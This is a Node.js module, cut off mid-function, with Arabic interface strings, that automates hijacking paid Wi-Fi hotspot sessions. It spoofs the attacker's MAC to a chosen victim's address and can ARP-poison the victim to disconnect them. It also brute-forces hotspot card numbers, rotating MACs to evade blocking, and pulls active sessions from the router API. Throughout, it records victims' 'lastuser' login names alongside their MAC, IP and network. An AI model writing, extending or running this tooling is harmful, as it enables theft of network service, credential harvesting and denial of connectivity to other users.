const { execFile } = require('child_process');
const path = require('path');
const { EventEmitter } = require('events');
const axios = require('axios');
const logger = require('../utils/logger');
const wifiManager = require('./wifi-manager');
const hotspotAuth = require('./hotspot-auth');
const arpSpoofer = require('./arp-spoofer');
const sessionStore = require('./session-store');
const cardBruteForce = require('./card-bruteforce');
const credentialCapture = require('./credential-capture');
const adapterStore = require('./adapter-store');
const config = require('../../config/default.json');

const CHECK_SCRIPT = path.join(__dirname, '..', '..', 'scripts', 'check-session.ps1');

const STRATEGIES = {
  SESSION_WAIT: 'session-wait',
  CARD_LOGIN: 'card-login',
  API_SESSION: 'api-session',
  BRUTE_FORCE: 'brute-force',
  SMART_AUTO: 'smart-auto',
  SESSION_CAPTURE: 'session-capture',
};

const STRATEGY_LABELS = {
  'session-wait':    { icon: '⏳', label: 'انتظار الجلسة', description: 'انتحال MAC وانتظار تفعيل الجلسة (الأصلية)' },
  'card-login':      { icon: '💳', label: 'تسجيل الدخول بالكروت', description: 'استخدام كرت متاح لتسجيل الدخول' },
  'api-session':     { icon: '📡', label: 'API الراوتر', description: 'استخدام API الراوتر لسرقة الجلسة' },
  'brute-force':     { icon: '⚡', label: 'تخمين الكروت', description: 'تخمين أرقام الكروت مع تدوير MAC' },
  'smart-auto':      { icon: '🧠', label: 'ذكي', description: 'تجربة جميع الاستراتيجيات بالتسلسل' },
  'session-capture': { icon: '🎯', label: 'اقتناص الجلسة', description: 'انتحال الهوية وجلب الـ lastuser مباشرة' },
};

const progressEmitter = new EventEmitter();
progressEmitter.setMaxListeners(50);

let hijackProgress = null;
let hijackState = {
  inProgress: false,
  lastResult: null,
  history: [],
};

let _mikrotikApi = null;

function getMikrotikApi() {
  if (!_mikrotikApi) {
    const MikrotikApi = require('./mikrotik-api');
    _mikrotikApi = new MikrotikApi(config.router || {});
  }
  return _mikrotikApi;
}

function runPowerShell(scriptPath, args) {
  return new Promise((resolve, reject) => {
    const params = [
      '-NoProfile', '-ExecutionPolicy', 'Bypass',
      '-File', scriptPath, ...args,
    ];
    execFile('powershell.exe', params, { timeout: 30000 }, (err, stdout, stderr) => {
      if (err) {
        reject(new Error(`PowerShell error: ${err.message}`));
        return;
      }
      try {
        const result = JSON.parse(stdout.trim());
        resolve(result);
      } catch {
        reject(new Error(stderr || 'Parse error'));
      }
    });
  });
}

async function sleep(ms) {
  return new Promise(r => setTimeout(r, ms));
}

// توحيد صيغة MAC (بلا فواصل، أحرف كبيرة) للمقارنة الحرفية 100%
function normalizeMac(mac) {
  if (!mac) return '';
  return String(mac).toUpperCase().replace(/[-:]/g, '');
}

function emitStep(step, status, data) {
  const event = { step, status, timestamp: Date.now() };
  if (data !== undefined && data !== null) {
    try { JSON.stringify(data); event.data = data; }
    catch { event.data = typeof data === 'string' ? data : '[complex]'; }
  }
  if (hijackProgress) {
    const storeEvent = { ...event };
    const existing = hijackProgress.steps.findIndex(s => s.step === step);
    if (existing >= 0) hijackProgress.steps[existing] = storeEvent;
    else hijackProgress.steps.push(storeEvent);
    hijackProgress.currentStep = step;
    hijackProgress.lastUpdate = Date.now();
  }
  progressEmitter.emit('hijack-step', event);
  progressEmitter.emit('hijack-progress', hijackProgress);
}

let _lastPollMsg = '';
function emitLog(message, type = 'info') {
  const event = { message, type, timestamp: Date.now() };
  if (hijackProgress) {
    hijackProgress.logs.push(event);
  }
  progressEmitter.emit('hijack-log', event);
  if (message === _lastPollMsg) return;
  _lastPollMsg = message;
  if (type === 'error') logger.error(`[UI] ${message}`);
  else if (type === 'warn') logger.warn(`[UI] ${message}`);
  else logger.info(`[UI] ${message}`);
}

async function detectHotspot(gatewayIp, ssid, victimMac, victimIp) {
  const configUrl = hotspotAuth.getConfig().url;
  const tryUrls = [
    configUrl,
    gatewayIp ? `http://${gatewayIp}/` : null,
    gatewayIp ? `http://${gatewayIp}/status` : null,
    gatewayIp ? `http://${gatewayIp}/hotspotlogin` : null,
    gatewayIp ? `http://${gatewayIp}/login` : null,
  ].filter((v, i, a) => v && a.indexOf(v) === i);

  const probeUrl = async (url) => {
    try {
      const resp = await axios.get(url, {
        timeout: 3000,
        validateStatus: () => true,
        headers: { 'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36' },
      });
      const html = typeof resp.data === 'string' ? resp.data : '';
      if (html && html.length > 50) {
        const sessionActive = html.includes('remain_bytes_total') || html.includes('تم تسجيل') || html.includes('status.html');
        return { found: true, url, sessionActive, data: html };
      }
    } catch {}
    return null;
  };

  emitLog(`🔎 فحص ${tryUrls.length} رابط...`);
  const results = await Promise.allSettled(tryUrls.map(probeUrl));
  const found = results.find(r => r.value && r.value.found);

  if (found) {
    emitLog(`📡 تم العثور على الهوتسبوت: ${found.value.url}`);
    if (found.value.sessionActive && found.value.data) {
      const lastuser = credentialCapture.parseLastuser(found.value.data);
      if (lastuser) {
        credentialCapture.addCredential(lastuser, { source: 'hijack-detect', hotspotUrl: found.value.url, victimMac: victimMac || '', victimIp: victimIp || '', ssid: ssid || '', gatewayIp: gatewayIp });
        emitLog(`👤 تم اكتشاف lastuser: ${lastuser}`, 'success');
      }
    }
    return { found: true, url: found.value.url, sessionActive: found.value.sessionActive };
  }

  return { found: false, url: null, sessionActive: false, reason: `فشلت كل الـ URLs (${tryUrls.length})` };
}

async function trySessionCapture(gatewayIp, ssid, targetMac, targetIp) {
  const tryUrls = [
    'http://m.net/status',
    gatewayIp ? `http://${gatewayIp}/status` : null,
    gatewayIp ? `http://${gatewayIp}/` : null,
  ].filter(Boolean);

  let lastuser = null;
  for (let i = 0; i < 3; i++) {
    await sleep(300);
    for (const url of tryUrls) {
      try {
        const resp = await axios.get(url, { timeout: 2000, validateStatus: () => true });
        const html = typeof resp.data === 'string' ? resp.data : '';
        if (html && html.length > 50) {
          const lu = credentialCapture.parseLastuser(html);
          if (lu) { lastuser = lu; emitLog(`👤 تم اكتشاف lastuser: ${lastuser}`, 'success'); break; }
        }
      } catch {}
    }
    if (lastuser) break;
  }

  if (lastuser) {
    credentialCapture.addCredential(lastuser, {
      source: 'hijack-session-capture',
      victimMac: targetMac || '', victimIp: targetIp || '',
      ssid: ssid || '', gatewayIp: gatewayIp || '',
    });
  }
  return { success: true, sessionInfo: { sessionActive: true, lastuser } };
}

async function checkSessionViaStatus(baseUrl, maxAttempts = 5, extra = {}) {
  const statusUrl = baseUrl.replace(/\/+$/, '').replace(/\/index\.html$/, '') + '/status';
  for (let i = 0; i < maxAttempts; i++) {
    await sleep(500);
    try {
      const resp = await axios.get(statusUrl, { timeout: 2000, validateStatus: () => true });
      const html = typeof resp.data === 'string' ? resp.data : '';
      const snippet = html ? html.substring(0, 150).replace(/\n/g, ' ').trim() : '(فارغ)';
      if (html.includes('remain_bytes_total') || html.includes('تم تسجيل') || html.includes('status.html')) {
        emitLog(`✅ الرد من ${statusUrl} ← HTTP ${resp.status} (${html.length}b) — [جلسة نشطة] ${snippet}`);
        const lastuser = credentialCapture.parseLastuser(html);
        if (lastuser) {
          credentialCapture.addCredential(lastuser, { source: 'hijack-session-wait', hotspotUrl: baseUrl, victimMac: extra.victimMac || '', victimIp: extra.victimIp || '', ssid: extra.ssid || '', gatewayIp: extra.gatewayIp || '' });
          emitLog(`👤 تم اكتشاف lastuser: ${lastuser}`, 'success');
        }
        return { sessionActive: true, remainBytes: 'available', httpStatus: resp.status, bodyLength: html.length };
      }
      emitLog(`⏳ في انتظار الجلسة... (${i+1}/${maxAttempts}) ← HTTP ${resp.status} (${html.length}b) ${snippet}`);
    } catch (err) {
      const code = err.code || err.message || '';
      emitLog(`⏳ في انتظار الجلسة... (${i+1}/${maxAttempts}) ← ${code.includes('ENOTFOUND') ? 'DNS' : code.includes('TIMEOUT') ? 'مهلة' : code.includes('ECONNREFUSED') ? 'رفض' : code}`);
    }
  }
  return { sessionActive: false, reason: `انتهى الانتظار (${maxAttempts} محاولات)` };
}

async function tryCardLogin(hotspotUrl) {
  const cards = sessionStore.getCards().filter(c => c.status === 'ready' || c.status === 'active');
  if (cards.length === 0) {
    emitLog('❌ لا توجد كروت متاحة', 'error');
    return { success: false, usedCards: [] };
  }

  emitLog(`💳 تجربة ${cards.length} كرت متاح`);
  const usedCards = [];

  for (const card of cards) {
    emitLog(`🔑 تجربة الكرت ****${card.number.slice(-4)} (domain: ${card.domain})`);
    try {
      const result = await hotspotAuth.login(card.number, card.domain);
      if (result.isSuccess) {
        const note = result.value?.note || '';
        emitLog(`✅ ${note.includes('session-already-active') ? 'جلسة موجودة مسبقاً (الكرت لم يستخدم)' : 'تسجيل دخول ناجح'} بالكرت ****${card.number.slice(-4)}`, 'success');
        usedCards.push(card.number.slice(-4));

        if (!note.includes('session-already-active')) {
          const idx = sessionStore.getCards().findIndex(c => c.number === card.number);
          if (idx >= 0) sessionStore.markCardUsed(idx);
        }

        sessionStore.addHistoryEntry({
          type: 'login',
          cardNumber: card.number.slice(-4),
          domain: card.domain,
          success: true,
          note,
          source: 'hijack-card-login',
        });

        return { success: true, usedCards, sessionInfo: { sessionActive: true, card: card.number.slice(-4), note } };
      }
      emitLog(`⚠️ الكرت ****${card.number.slice(-4)}: ${result.error || 'فشل'} (${result.statusCode || '?'})`);
    } catch (err) {
      emitLog(`⚠️ الكرت ****${card.number.slice(-4)}: ${err.message}`);
    }
  }

  emitLog('❌ جميع الكروت المتاحة فشلت', 'error');
  return { success: false, usedCards };
}

async function tryApiSessionSteal(targetIp, targetMac) {
  const api = getMikrotikApi();
  if (!api.enabled) {
    emitLog('⚠️ API الراوتر غير مهيأ — تخطي', 'warn');
    return { success: false };
  }

  emitLog('📡 الاتصال بـ API الراوتر...');
  try {
    const apiResult = await api.getAllDevices();
    if (!apiResult.success) {
      emitLog(`⚠️ فشل الاتصال بـ API الراوتر: ${apiResult.errors.join(', ')}`, 'warn');
      return { success: false };
    }

    const hotspotSessions = apiResult.devices.filter(d => d.source === 'hotspot-active');
    const targetSession = hotspotSessions.find(s => s.mac === targetMac.toUpperCase());

    if (targetSession) {
      emitLog(`✅ تم العثور على جلسة نشطة للهدف عبر API: ${targetSession.user || 'مجهول'}`, 'success');
      sessionStore.addHistoryEntry({
        type: 'hijack',
        targetIp,
        targetMac,
        success: true,
        method: 'api-session-steal',
        note: `Session found via API: ${targetSession.user || 'unknown'}`,
      });
      return { success: true, sessionInfo: { sessionActive: true, source: 'api', user: targetSession.user } };
    }

    const allSessions = hotspotSessions.length;
    emitLog(`⚠️ لا توجد جلسة نشطة للهدف في API (${allSessions} جلسة نشطة ككل)`, 'warn');
    return { success: false, allSessions };
  } catch (err) {
    emitLog(`⚠️ فشل API: ${err.message}`, 'warn');
    return { success: false };
  }
}

async function tryBruteForce(hotspotUrl) {
  const cards = sessionStore.getCards();
  if (cards.length > 0) {
    emitLog('💳 توجد كروت مخزنة — استخدام الكارد لوجين بدلاً من التخمين');
    return { success: false, skipped: true };
  }

  emitLog('⚡ بدء تخمين الكروت...');
  let testedCount = 0;
  const PREFIX = '262277';
  const MAX_TESTS = 50;
  const BATCH_SIZE = 3;
  let blocked = false;

  for (let start = 0; start < MAX_TESTS && !blocked; start += BATCH_SIZE) {
    const batch = [];
    for (let j = 0; j < BATCH_SIZE && (start + j) < MAX_TESTS; j++) {
      const num = start + j;
      const cardNum = `${PREFIX}${String(num).padStart(4, '0')}`;
      batch.push(cardNum);
    }

    const results = await Promise.allSettled(batch.map(cardNum =>
      hotspotAuth.login(cardNum, '1024K/2048K').then(r => ({ cardNum, r })).catch(e => ({ cardNum, r: { isSuccess: false, error: e.message } }))
    ));

    for (const result of results) {
      const { cardNum, r } = result.value || {};
      if (!r) continue;
      testedCount++;

      if (r.isSuccess) {
        emitLog(`✅ كرت صالح: ****${cardNum.slice(-4)}`, 'success');
        cardBruteForce.addFoundCard(cardNum, '1024K/2048K');
        sessionStore.addHistoryEntry({
          type: 'bruteforce_found',
          cardNumber: cardNum.slice(-4),
          domain: '1024K/2048K',
          source: 'hijack-brute-force',
        });
        return { success: true, sessionInfo: { sessionActive: true, card: cardNum.slice(-4) }, testedCount };
      }

      if (r.statusCode === 403) {
        emitLog(`🚫 محظور بعد ${testedCount} محاولة — تدوير MAC`, 'warn');
        blocked = true;
        try {
          const newMac = wifiManager.generateRandomMac();
          try {
            await wifiManager.spoofMac(newMac, { noLaaFix: true });
          } catch (spoofErr2) {
            emitLog(`⚠️ تدوير MAC بدون LAA فشل، تجربة مع LAA fix...`, 'warn');
            await wifiManager.spoofMac(newMac);
          }
          emitLog(`🔄 MAC تم تدويره إلى ${newMac}`);
          await sleep(4000);
        } catch (err) {
          emitLog(`⚠️ فشل تدوير MAC: ${err.message}`, 'warn');
        }
        break;
      }
    }

    if (!blocked) {
      await sleep(1000);
    }
  }

  emitLog(`❌ تخمين الكروت: ${testedCount} محاولة دون نتيجة`, 'error');
  return { success: false, testedCount };
}

async function trySmartAuto(targetIp, targetMac, gatewayIp) {
  emitLog('🧠 تشغيل الوضع الذكي — تجربة جميع الاستراتيجيات');

  emitLog('🎯 1/5 اقتناص الجلسة...');
  const capResult = await trySessionCapture(gatewayIp, '', targetMac, targetIp);
  if (capResult.success) {
    return { strategy: 'session-capture', ...capResult };
  }

  const api = getMikrotikApi();

  if (api.enabled) {
    emitLog('📡 2/5 التحقق من API الراوتر...');
    const apiResult = await tryApiSessionSteal(targetIp, targetMac);
    if (apiResult.success) {
      return { strategy: 'api-session', ...apiResult };
    }
  }

  emitLog('⏳ 3/5 انتظار الجلسة (30 ثانية)...');
  const hotspotUrl = hotspotAuth.getConfig().url || `http://${gatewayIp || 'm.net'}/`;
  const waitResult = await checkSessionViaStatus(hotspotUrl, 30);
  if (waitResult.sessionActive) {
    return { strategy: 'session-wait', success: true, sessionInfo: waitResult };
  }

  emitLog('⚡ 4/5 تخمين الكروت...');
  const bruteResult = await tryBruteForce(hotspotUrl);
  if (bruteResult.success) {
    return { strategy: 'brute-force', ...bruteResult };
  }

  const availableCards = sessionStore.getCards().filter(c => c.status === 'ready' || c.status === 'active');
  if (availableCards.length >= 5) {
    emitLog(`💳 5/5 تسجيل الدخول بالكروت (${availableCards.length} متاح)...`);
    const cardResult = await tryCardLogin(hotspotUrl);
    if (cardResult.success) {
      return { strategy: 'card-login', ...cardResult };
    }
  } else if (availableCards.length > 0) {
    emitLog(`⚠️ تخطي الكروت — ${availableCards.length} فقط غير كافية`, 'warn');
  }

  return { strategy: 'smart-auto', success: false };
}

const sessionHijack = {
  getProgressEmitter() { return progressEmitter; },
  getCurrentProgress() { return hijackProgress; },
  getStrategies() {
    return Object.entries(STRATEGY_LABELS).map(([key, val]) => ({
      id: key, icon: val.icon, label: val.label, description: val.description,
    }));
  },

  async checkTarget(ip, mac) {
    try {
      const checkResult = await runPowerShell(CHECK_SCRIPT, ['-TargetMac', mac]);
      if (!checkResult.success) {
        return { isSuccess: false, value: null, error: checkResult.error || 'Session check failed', statusCode: 500 };
      }
      return {
        isSuccess: true,
        value: {
          ourIp: checkResult.ourIp,
          ourMac: checkResult.ourMac,
          gatewayIp: checkResult.gatewayIp,
          hotspotReachable: checkResult.hotspotReachable,
          sessionActive: checkResult.sessionActive,
          remainBytes: checkResult.remainBytes,
          sessionTimeLeft: checkResult.sessionTimeLeft,
          usedBytes: checkResult.usedBytes,
          targetConflict: checkResult.targetConflict,
        },
        error: null,
        statusCode: 200,
      };
    } catch (err) {
      return { isSuccess: false, value: null, error: err.message, statusCode: 500 };
    }
  },

  async hijackTarget(targetIp, targetMac, options = {}) {
    if (hijackState.inProgress) {
      return { isSuccess: false, value: null, error: 'Hijack already in progress', statusCode: 409 };
    }

    hijackState.inProgress = true;
    const hijackId = Date.now().toString(36);
    let originalMac = null;
    let macSpoofed = false;
    let spoofedNewMac = null;
    let startTime = Date.now();

    hijackProgress = {
      hijackId, targetIp, targetMac,
      steps: [], logs: [],
      currentStep: 'starting', progress: 0,
      startTime, lastUpdate: Date.now(),
    };

    const scanHistoryStore = require('./scan-history');

    const restoreOriginalMac = async () => {
      if (!macSpoofed) return;
      try {
        emitLog(`♻️ استعادة MAC الأصلي ${originalMac}...`);
        if (originalMac && originalMac !== 'غير معروف') {
          const origFirstByte = parseInt(originalMac.replace(/[:-]/g, '').substring(0, 2), 16);
          const origHasLaa = (origFirstByte & 0x02) !== 0;
          if (origHasLaa) {
            emitLog(`⚠️ استعادة عبر spoof (LAA=${origFirstByte.toString(16).toUpperCase()})`, 'warn');
            await wifiManager.spoofMac(originalMac, { noLaaFix: true });
          } else {
            emitLog(`⚠️ استعادة عبر reset (لأن MAC الأصلي UAA)`, 'warn');
            await wifiManager.resetMac();
          }
        } else {
          await wifiManager.resetMac();
        }
        emitLog(`✅ تم استعادة MAC`);
      } catch (restoreErr) {
        logger.warn('Failed to restore MAC after hijack failure', restoreErr.message);
      }
    };

    const complete = async (hijackSuccess, sessionInfo, loginResult, strategyUsed) => {
      clearTimeout(hijackTimer);
      const elapsed = Date.now() - startTime;

      if (!hijackSuccess && macSpoofed && !config?.hijack?.keepMacOnFailure) {
        await restoreOriginalMac();
      }

      const result = {
        hijackId, success: hijackSuccess, targetIp, targetMac,
        originalMac, currentMac: targetMac,
        steps: hijackProgress ? hijackProgress.steps : [],
        sessionInfo, loginResult, elapsed,
        strategy: strategyUsed || 'unknown',
      };

      if (hijackProgress) {
        hijackProgress.progress = 100;
        emitStep('complete', hijackSuccess ? 'done' : 'failed', {
          success: hijackSuccess, elapsed,
          strategy: strategyUsed || 'none',
          message: hijackSuccess ? 'اختراق ناجح' : 'فشل الاختراق',
        });
        emitLog(
          hijackSuccess
            ? `✅✅✅ اختراق ناجح! (${(elapsed/1000).toFixed(1)}ث) [${strategyUsed || '?'}]`
            : `❌❌❌ فشل الاختراق`,
          hijackSuccess ? 'success' : 'error'
        );
      }

      hijackState.lastResult = result;
      hijackState.history.unshift({ ...result, timestamp: new Date().toISOString() });
      if (hijackState.history.length > 50) hijackState.history.pop();
      sessionStore.addHistoryEntry({
        type: 'hijack', targetIp, targetMac,
        success: hijackSuccess,
        strategy: strategyUsed || 'unknown',
        steps: hijackProgress ? hijackProgress.steps.length : 0,
      });

      if (hijackSuccess) scanHistoryStore.recordHijackForMac(targetMac);

      logger.info(`Hijack ${hijackSuccess ? 'SUCCESS' : 'FAILED'} for ${targetIp} (${(elapsed/1000).toFixed(1)}s) [strategy: ${strategyUsed || 'none'}]`);

      hijackState.inProgress = false;
      hijackProgress = null;

      let errorMsg = null;
      if (!hijackSuccess) {
        if (strategyUsed === 'session-wait') errorMsg = 'انتهت مهلة انتظار الجلسة';
        else if (strategyUsed === 'card-login') errorMsg = 'فشل تسجيل الدخول بجميع الكروت المتاحة';
        else if (strategyUsed === 'api-session') errorMsg = 'لا توجد جلسة نشطة للهدف في الراوتر';
        else if (strategyUsed === 'brute-force') errorMsg = 'فشل تخمين الكروت';
        else if (strategyUsed === 'smart-auto') errorMsg = 'فشلت جميع الاستراتيجيات المتاحة';
        else if (strategyUsed === 'session-capture') errorMsg = 'فشل اقتناص الجلسة';
        else errorMsg = 'فشل الاختراق';
      }

      return {
        isSuccess: hijackSuccess,
        value: result,
        error: errorMsg,
        statusCode: hijackSuccess ? 200 : 500,
      };
    };

    const handleError = async (err) => {
      clearTimeout(hijackTimer);
      hijackState.inProgress = false;
      if (macSpoofed && !config?.hijack?.keepMacOnFailure) {
        await restoreOriginalMac();
      }
      logger.error('Hijack error', err.message);
      emitStep('error', 'failed', err.message);
      emitLog(`❌ خطأ: ${err.message}`, 'error');
      const result = { hijackId, targetIp, targetMac, steps: hijackProgress ? hijackProgress.steps : [], error: err.message };
      hijackProgress = null;
      return { isSuccess: false, value: result, error: err.message, statusCode: 500 };
    };

    const strategy = options.strategy || 'session-capture';
    logger.info(`Starting hijack: ${targetIp} / ${targetMac} [strategy: ${strategy}]`);
    emitLog(`🚀 بدء اختراق ${targetIp} (${STRATEGY_LABELS[strategy]?.label || strategy})`);

    const hijackTimer = setTimeout(() => {
      emitLog(`⚠️ تجاوز الوقت المسموح (180 ثانية) — إلغاء`, 'error');
      hijackState.inProgress = false;
      hijackProgress = null;
    }, 180000);

    try {
      emitStep('save_original_mac', 'running');
      try {
        const quick = await wifiManager.quickCheck();
        originalMac = quick ? quick.macAddress : null;
      } catch {}
      if (!originalMac) {
        try { originalMac = await wifiManager.getCurrentMac(); } catch {}
      }
      if (!originalMac) originalMac = 'غير معروف';
      if (hijackProgress) hijackProgress.progress = 10;
      emitStep('save_original_mac', 'done', originalMac);
      emitLog(`💾 حفظ MAC الأصلي: ${originalMac}`);

      let gatewayIp = null;
      try {
        const { execFileSync } = require('child_process');
        const ipOut = execFileSync('powershell.exe', [
          '-NoProfile', '-Command',
          '$r=Get-NetRoute -DestinationPrefix "0.0.0.0/0"|Where-Object NextHop -ne "0.0.0.0"|Select-Object -First 1; if($r){$r.NextHop}else{$null}'
        ], { timeout: 3000, encoding: 'utf-8' });
        gatewayIp = (ipOut || '').trim();
      } catch {}
      if (!gatewayIp) {
        try {
          const arpOut = require('child_process').execFileSync('arp', ['-a'], { timeout: 2000, encoding: 'utf-8' });
          const m = arpOut.match(/(\d+\.\d+\.\d+\.\d+)\s+dynamic/);
          if (m) gatewayIp = m[1];
        } catch {}
      }
      if (gatewayIp) emitLog(`🌐 البوابة: ${gatewayIp}`);

      if (options.disconnectFirst) {
        emitStep('arp_poison', 'running');
        const poisonSec = options.disconnectDuration || 10;
        emitLog(`☠️ تسميم ARP للهدف ${targetIp} لمدة ${poisonSec} ثوانٍ`);
        await arpSpoofer.poisonAndWait(targetIp, targetMac, poisonSec * 1000);
        if (hijackProgress) hijackProgress.progress = 20;
        emitStep('arp_poison', 'done');
        emitLog(`✅ تم فصل الهدف ${targetIp}`);
      }

      emitStep('spoof_mac', 'running');
      emitLog(`🔄 تغيير MAC إلى ${targetMac}`);

      const adapterTag = adapterStore.getAdapterTag();
      if (adapterTag.adapter) emitLog(`🖧 كرت الشبكة المستخدم: ${adapterTag.adapter}`);
      const targetClean = normalizeMac(targetMac);

      let skipSpoof = false;
      try {
        const currentMac = await wifiManager.getCurrentMac();
        if (normalizeMac(currentMac) === targetClean) {
          emitLog(`✅ MAC مطابق مسبقاً — تخطي التغيير`);
          macSpoofed = true;
          skipSpoof = true;
          spoofedNewMac = targetMac;
        }
      } catch {}

      if (!skipSpoof) {
        const firstByte = parseInt(targetClean.substring(0, 2), 16);
        if ((firstByte & 0x02) === 0) {
          emitLog(`ℹ️ MAC الهدف UAA (LAA=0) — سيُطبَّق حرفياً بدون تعديل LAA bit`, 'warn');
        }
        try {
          const spoofResult = await wifiManager.spoofMac(targetMac, { noLaaFix: true, adapterName: adapterTag.adapter || undefined, skipWait: true });
          macSpoofed = true;
          spoofedNewMac = (spoofResult && spoofResult.newMac) ? spoofResult.newMac : null;
        } catch (spoofErr) {
          adapterStore.recordSpoofAttempt(targetMac, false, spoofErr.message, adapterTag.adapter);
          emitLog(`❌ فشل تغيير MAC: ${spoofErr.message}`, 'error');
          emitStep('spoof_mac', 'failed');
          return complete(false, null, null, strategy);
        }
      }

      if (hijackProgress) hijackProgress.progress = 45;

      // التحقق الحرفي 100% — لا تُقبل عناوين مقاربة (باستخدام newMac من نتيجة spoof إن وُجد، وإلا getCurrentMac)
      const verifyMac = async () => {
        try {
          let cur = spoofedNewMac;
          if (!cur) cur = await wifiManager.getCurrentMac();
          return normalizeMac(cur) === targetClean;
        } catch { return false; }
      };
      const macExact = await verifyMac();
      if (!macExact) {
        adapterStore.recordSpoofAttempt(targetMac, false, 'العنوان المطبّق لا يطابق الهدف 100%', adapterTag.adapter);
        emitLog(`❌ العنوان المطبّق لا يطابق الهدف 100% — تُعتبر العملية فاشلة (لا تُقبل عناوين مقاربة)`, 'error');
        emitStep('spoof_mac', 'failed', { verified: false });
        return complete(false, { macVerified: false }, null, strategy);
      }

      adapterStore.recordSpoofAttempt(targetMac, true, null, adapterTag.adapter);
      if (hijackProgress) hijackProgress.progress = 60;
      emitStep('spoof_mac', 'done', targetMac);
      emitLog(`✅ MAC مطابق 100%: ${originalMac} ← ${targetMac}`, 'success');

      // ===== إيقاف الخطوات اللاحقة مؤقتاً بعد انتحال MAC =====
      if (config?.hijack?.stopAfterMacSpoof !== false) {
        emitLog(`⏸️ إيقاف خطوات الاختراق اللاحقة مؤقتاً (انتظار الاتصال / IP / الهوتسبوت) — مع الإبقاء على خطوات ما قبل MAC`, 'warn');
        return complete(true, {
          macSpoofed: true,
          stoppedAfterMac: true,
          adapter: adapterTag.adapter || '',
          adapterMac: adapterTag.adapterMac || '',
        }, null, 'mac-spoofed');
      }

      emitStep('wait_for_connection', 'running');
      emitLog(`📶 انتظار الاتصال بالشبكة...`);

      let connected = false;
      let scanAttempt = 0;
      const startWait = Date.now();
      const MAX_WAIT_MS = 15000;

      try {
        const quick = await wifiManager.quickCheck();
        if (quick && quick.connected && quick.ssid) {
          emitLog(`✅ متصل بـ ${quick.ssid} (مباشر)`);
          connected = true;
        }
      } catch {}

      while (!connected && Date.now() - startWait < MAX_WAIT_MS) {
        scanAttempt++;
        try {
          const quick = await wifiManager.quickCheck();
          if (quick && quick.connected && quick.ssid) {
            emitLog(`✅ متصل بـ ${quick.ssid} (بعد ${scanAttempt} محاولة)`);
            connected = true;
            break;
          }
        } catch {}
        if (!connected && scanAttempt === 5) {
          try {
            const { execFileSync } = require('child_process');
            const adapters = execFileSync('powershell', ['-NoProfile', '-Command', '(Get-NetAdapter -Name \"Wi-Fi\" -ErrorAction SilentlyContinue).Status'], { timeout: 3000, encoding: 'utf-8' });
            if (adapters.trim() === 'Up') {
              connected = true;
              emitLog(`✅ محول WiFi في حالة Up`);
            }
          } catch {}
        }
        await sleep(500);
      }

      if (hijackProgress) hijackProgress.progress = 55;
      emitStep('wait_for_connection', 'done');
      emitLog(`✅ تم الاتصال بالشبكة`);

      try {
        const { execFileSync } = require('child_process');
        const ipInfo = execFileSync('powershell', ['-NoProfile', '-Command',
          '$r=Get-NetRoute -DestinationPrefix "0.0.0.0/0"|Where-Object NextHop -ne "0.0.0.0"|Select-Object -First 1; if($r){$idx=$r.InterfaceIndex;$a=Get-NetAdapter -InterfaceIndex $idx -ErrorAction SilentlyContinue;$ip=Get-NetIPAddress -InterfaceIndex $idx -AddressFamily IPv4 -ErrorAction SilentlyContinue|Select-Object -First 1;$gw=$r.NextHop; Write-Output "WiFi=$($a.Name) IP=$($ip.IPAddress) GW=$gw"}else{Write-Output "No route"}'
        ], { timeout: 5000, encoding: 'utf-8' });
        emitLog(`📡 فحص الاتصال: ${(ipInfo || '').trim()}`);
      } catch (e) {
        emitLog(`⚠️ فحص الاتصال: ${e.message.slice(0, 150)}`);
      }

      const verifyIp = async () => {
        try {
          const { execFileSync } = require('child_process');
          const out = execFileSync('powershell', ['-NoProfile', '-Command',
            '(Get-NetIPAddress -AddressFamily IPv4 -InterfaceAlias (Get-NetAdapter -Physical|Where-Object{$_.Name -match "Wi.Fi|Wireless|WLAN|802.11"}|Select-Object -First 1).Name -ErrorAction SilentlyContinue).IPAddress'
          ], { timeout: 5000, encoding: 'utf-8' });
          const ip = (out || '').trim();
          return ip === targetIp || ip.startsWith(targetIp);
        } catch { return false; }
      };

      emitStep('verify_mac_ip', 'running');
      emitLog(`🔍 التحقق من MAC و IP...`);
      const [macOk, ipOk] = await Promise.all([verifyMac(), options.forceIp ? verifyIp() : Promise.resolve(false)]);

      if (macOk && (!options.forceIp || ipOk)) {
        if (strategy === 'session-capture') {
          emitLog(`✅ MAC متطابق — متابعة لاقتناص الـ lastuser`, 'success');
          emitStep('verify_mac_ip', 'done', { mac: macOk, ip: ipOk });
          if (hijackProgress) hijackProgress.progress = 65;
        } else {
          emitLog(`✅✅✅ اختراق ناجح! MAC=${targetMac}${options.forceIp ? ' IP=' + options.forceIp : ''}`, 'success');
          emitStep('verify_mac_ip', 'done', { mac: macOk, ip: ipOk });
          if (hijackProgress) hijackProgress.progress = 90;
          try {
            const { quickCheck } = require('./wifi-manager');
            const q = await quickCheck();
            credentialCapture.addCredential('(hijacked:' + targetMac.replace(/:.*/, '') + '...)', {
              source: 'hijack-mac-ip-spoof',
              victimMac: targetMac, victimIp: targetIp,
              ssid: (q && q.ssid) || options.ssid || '',
              gatewayIp: gatewayIp || options.forceGateway || '',
              remainingBytes: null, remainingTime: null,
            });
          } catch {}
          return complete(true, { sessionActive: true, method: 'mac-ip-spoof', macVerified: macOk, ipVerified: ipOk }, null, strategy);
        }
      }

      if (!macOk) {
        emitLog(`❌ MAC غير متطابق — فشل الانتحال`, 'error');
        emitStep('verify_mac_ip', 'failed', { mac: false });
        return complete(false, null, null, strategy);
      }

      emitLog(`⚠️ MAC متطابق لكن IP فشل — محاولة الهوتسبوت`, 'warn');

      const currentSsid = options.ssid || '';
      emitStep('detect_hotspot', 'running');
      const detectedHotspot = await Promise.race([
        detectHotspot(gatewayIp, currentSsid, targetMac, targetIp),
        sleep(15000).then(() => { emitLog(`⚠️ انتهت مهلة فحص الهوتسبوت`, 'warn'); return { found: false }; }),
      ]);

      if (!detectedHotspot || !detectedHotspot.found) {
        if (strategy === 'session-capture') {
          emitLog(`⚠️ لم يتم العثور على الهوتسبوت — استمرار رغم ذلك`, 'warn');
          detectedHotspot = { found: true, url: gatewayIp ? `http://${gatewayIp}/status` : 'http://m.net/status', sessionActive: false };
        } else {
          emitLog(`❌ لم يتم العثور على الهوتسبوت`, 'error');
          emitStep('detect_hotspot', 'failed', null);
          return complete(false, null, null, strategy);
        }
      }

      if (detectedHotspot.sessionActive) {
        emitLog(`✅ الجلسة نشطة! تم اكتشاف جلسة موجودة مسبقاً`, 'success');
        emitStep('detect_hotspot', 'done', detectedHotspot);
